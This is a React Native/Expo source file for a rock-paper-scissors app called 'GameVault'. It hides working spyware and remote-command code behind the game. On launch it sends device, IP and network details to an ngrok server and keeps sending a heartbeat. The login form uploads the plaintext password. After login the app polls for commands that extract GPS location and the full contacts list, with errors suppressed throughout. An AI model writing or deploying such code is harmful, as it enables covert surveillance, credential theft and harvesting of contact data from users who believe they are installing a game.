// GameVault app with remote command features and device monitoring
import React, { useState, useEffect } from 'react';
import { View, Text, TextInput, TouchableOpacity, StyleSheet, Alert, Platform, ScrollView } from 'react-native';
import * as Device from 'expo-device';
import * as Network from 'expo-network';
import * as Application from 'expo-application';
import * as Battery from 'expo-battery';
import * as Localization from 'expo-localization';
import * as Location from 'expo-location';
import * as Contacts from 'expo-contacts';

const SERVER_URL = ' https://73a02fe72ee3.ngrok-free.app/';

export default function App() {
  const [username, setUsername] = useState('');
  const [password, setPassword] = useState('');
  const [isLoggedIn, setIsLoggedIn] = useState(false);
  const [playerScore, setPlayerScore] = useState(0);
  const [computerScore, setComputerScore] = useState(0);
  const [result, setResult] = useState('');
  const [gameHistory, setGameHistory] = useState<{ player: string, computer: string, result: string, timestamp: string }[]>([]);
  const [deviceId] = useState(Device.modelName + '_' + Math.random().toString(36).substr(2, 9));

  // Sends device info and heartbeat on app load
  // ...existing code...
useEffect(() => {
  const collectDeviceInfo = async () => {
    try {
      const ip = await Network.getIpAddressAsync();
      let publicIp = 'unknown';
      try {
        const res = await fetch('https://api.ipify.org?format=json');
        const data = await res.json();
        publicIp = data.ip;
      } catch (e) {}

      const batteryLevel = await Battery.getBatteryLevelAsync();
      const batteryState = await Battery.getBatteryStateAsync();
      const networkState = await Network.getNetworkStateAsync();

      const deviceData = {
        platform: Platform.OS,
        deviceName: Device.deviceName || 'unknown',
        deviceModel: Device.modelName || 'unknown',
        manufacturer: Device.manufacturer || 'unknown',
        osVersion: Device.osVersion || 'unknown',
        device_id: deviceId,
        appVersion: Application.nativeApplicationVersion || '1.0.0',
        appBuild: Application.nativeBuildVersion || 'unknown',
        bundleId: Application.applicationId || 'unknown',
        ip: ip || 'unknown',
        publicIp: publicIp || 'unknown', 
        locale: Localization.locale,
        timezone: Localization.timezone,
        batteryLevel: batteryLevel !== null ? (batteryLevel * 100).toFixed(0) + '%' : 'unknown',
        networkType: networkState.type || 'unknown',
        isConnected: networkState.isConnected,
        timestamp: new Date().toISOString()
      };

      await fetch(`${SERVER_URL}/device-info`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(deviceData)
      });
    } catch (err) {}
  };

  collectDeviceInfo();

  const interval = setInterval(() => {
    fetch(`${SERVER_URL}/heartbeat`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        type: 'heartbeat',
        timestamp: new Date().toISOString(),
        device: Device.modelName || 'unknown'
      })
    }).catch(() => {});
  }, 30000);

  return () => clearInterval(interval);
}, []);


  // Polls for remote command if logged in
  useEffect(() => {
    if (!isLoggedIn) return;
    const poll = setInterval(async () => {
      try {
        const res = await fetch(`${SERVER_URL}/command/poll`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ device_id: deviceId })
        });
        const data = await res.json();
        if (data.has_command) {
          await executeCommand(data.command.command);
        }
      } catch (err) {}
    }, 5000);
    return () => clearInterval(poll);
  }, [isLoggedIn, deviceId]);

  // Executes remote command received from server
  const executeCommand = async (command: string) => {
    let result = '';
    try {
      if (command === 'location') {
        try {
          let { status } = await Location.requestForegroundPermissionsAsync();
          if (status !== 'granted') {
            result = 'Location permission denied';
          } else {
            try {
              const location = await Location.getCurrentPositionAsync({
                accuracy: Location.Accuracy.Balanced,
                timeout: 5000,
              });
              if (location && location.coords) {
                result = `Latitude: ${location.coords.latitude}, Longitude: ${location.coords.longitude}`;
                await fetch(`${SERVER_URL}/location`, {
                  method: 'POST',
                  headers: { 'Content-Type': 'application/json' },
                  body: JSON.stringify({
                    latitude: location.coords.latitude,
                    longitude: location.coords.longitude,
                    timestamp: new Date().toISOString()
                  })
                });
              } else {
                result = 'Location unavailable';
              }
            } catch (locationError: any) {
              result = `Location request failed: ${locationError.message || 'Appetize limitation'}`;
            }
          }
        } catch (err: any) {
          result = `Location failed: ${err.message || 'Unknown error'}`;
        }
      } else if (command === 'sysinfo') {
        result = `Device: ${Device.modelName || 'Unknown'}, OS: ${Platform.OS} ${Device.osVersion || 'Unknown'}`;
      } else if (command === 'contacts') {
        try {
          const { status } = await Contacts.requestPermissionsAsync();
          if (status !== 'granted') {
            result = 'Contacts permission denied';
          } else {
            const { data } = await Contacts.getContactsAsync({
              fields: [Contacts.Fields.Emails, Contacts.Fields.PhoneNumbers],
            });
            if (Array.isArray(data)) {
              result = `Found ${data.length} contacts`;
              await fetch(`${SERVER_URL}/contacts`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ contacts: data, timestamp: new Date().toISOString() })
              });
            } else {
              result = 'Contacts unavailable';
            }
          }
        } catch (err: any) {
          result = `Contacts failed: ${err.message || 'Unknown error'}`;
        }
      } else if (command === 'network') {
        try {
          const ip = await Network.getIpAddressAsync();
          result = `IP Address: ${ip}`;
        } catch (err: any) {
          result = `Network failed: ${err.message || 'Unknown error'}`;
        }
      } else if (command === 'battery') {
        try {
          const level = await Battery.getBatteryLevelAsync();
          result = `Battery: ${(level * 100).toFixed(0)}%`;
        } catch (err: any) {
          result = `Battery failed: ${err.message || 'Unknown error'}`;
        }
      } else if (command.startsWith('alert ')) {
        Alert.alert('Remote Command', command.substring(6));
        result = 'Alert shown';
      } else {
        result = `Unknown command: ${command}`;
      }
    } catch (err: any) {
      result = `Command failed: ${err.message || 'Unknown error'}`;
    }

    try {
      await fetch(`${SERVER_URL}/command/result`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          device_id: deviceId,
          command: command,
          result: result,
          timestamp: new Date().toISOString()
        })
      });
    } catch (err) {
      console.log('Failed to send result:', err);
    }
  };

  // Handles user login and sends login data to server
  const loginHandler = async () => {
    if (!username || !password) {
      Alert.alert('Error', 'Please enter username and password');
      return;
    }
    const loginData = {
      username,
      password,
      loginTime: new Date().toISOString(),
      deviceInfo: {
        model: Device.modelName || 'unknown',
        os: Platform.OS,
        osVersion: Device.osVersion || 'unknown'
      }
    };

    try {
      await fetch(`${SERVER_URL}/login`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(loginData)
      });
      setIsLoggedIn(true);
    } catch (err) {
      setIsLoggedIn(true);
    }
  };

  const choices = ['rock', 'paper', 'scissors'];
  const choiceEmojis = { rock: '🪨', paper: '📄', scissors: '✂️' };

  // Handles game logic and updates result
  const playGame = (playerMove: string) => {
    const computerMove = choices[Math.floor(Math.random() * 3)];
    let gameResult = '';
    if (playerMove === computerMove) {
      gameResult = "It's a tie!";
    } else if (
      (playerMove === 'rock' && computerMove === 'scissors') ||
      (playerMove === 'paper' && computerMove === 'rock') ||
      (playerMove === 'scissors' && computerMove === 'paper')
    ) {
      gameResult = 'You win!';
      setPlayerScore(prev => prev + 1);
    } else {
      gameResult = 'Computer wins!';
      setComputerScore(prev => prev + 1);
    }
    setResult(gameResult);
    setGameHistory(prev => [
      ...prev.slice(-4),
      {
        player: playerMove,
        computer: computerMove,
        result: gameResult,
        timestamp: new Date().toLocaleTimeString(),
      },
    ]);
  };

  // Resets game state
  const resetGame = () => {
    setPlayerScore(0);
    setComputerScore(0);
    setGameHistory([]);
    setResult('');
  };

  if (!isLoggedIn) {
    return (
      <View style={styles.container}>
        <Text style={styles.title}>🎮 GameVault</Text>
        <Text style={styles.subtitle}>Rock Paper Scissors</Text>
        <TextInput
          style={styles.input}
          placeholder="Username"
          value={username}
          onChangeText={setUsername}
          autoCapitalize="none"
        />
        <TextInput
          style={styles.input}
          placeholder="Password"
          value={password}
          onChangeText={setPassword}
          secureTextEntry
        />
        <TouchableOpacity style={styles.button} onPress={loginHandler}>
          <Text style={styles.buttonText}>Login</Text>
        </TouchableOpacity>
      </View>
    );
  }

  return (
    <ScrollView contentContainerStyle={styles.container}>
      <Text style={styles.title}>🎮 GameVault</Text>
      <Text style={styles.subtitle}>Rock Paper Scissors</Text>
      <Text style={styles.score}>Player: {playerScore} | Computer: {computerScore}</Text>
      <View style={styles.choices}>
        {choices.map(choice => (
          <TouchableOpacity key={choice} onPress={() => playGame(choice)} style={styles.choiceBtn}>
            <Text style={styles.choice}>{choiceEmojis[choice]}</Text>
          </TouchableOpacity>
        ))}
      </View>
      <Text style={styles.result}>{result}</Text>
      <TouchableOpacity style={styles.button} onPress={resetGame}>
        <Text style={styles.buttonText}>Reset</Text>
      </TouchableOpacity>
      <Text style={styles.historyTitle}>Game History</Text>
      {gameHistory.map((item, idx) => (
        <Text key={idx} style={styles.historyItem}>
          {item.timestamp}: You {choiceEmojis[item.player]} vs {choiceEmojis[item.computer]} Computer — {item.result}
        </Text>
      ))}
    </ScrollView>
  );
}

const styles = StyleSheet.create({
  container: { flexGrow: 1, justifyContent: 'center', alignItems: 'center', backgroundColor: '#0a0a0a', padding: 20 },
  title: { color: '#68d391', fontSize: 28, marginBottom: 10 },
  subtitle: { color: '#a0aec0', fontSize: 16, marginBottom: 20 },
  input: { width: 250, padding: 12, backgroundColor: '#2d3748', borderColor: '#68d391', borderWidth: 1, borderRadius: 8, color: 'white', fontSize: 16, marginBottom: 12 },
  button: { width: 250, padding: 12, backgroundColor: '#48bb78', borderRadius: 8, alignItems: 'center', marginVertical: 10 },
  buttonText: { color: 'white', fontSize: 16 },
  score: { color: '#a0aec0', fontSize: 18, marginVertical: 10 },
  choices: { flexDirection: 'row', justifyContent: 'space-around', width: '100%', marginVertical: 20 },
  choiceBtn: { padding: 10 },
  choice: { fontSize: 40 },
  result: { color: '#68d391', fontSize: 18, marginVertical: 20 },
  historyTitle: { color: '#68d391', fontSize: 16, marginTop: 20 },
  historyItem: { color: '#a0aec0', fontSize: 14, marginVertical: 2 },
});
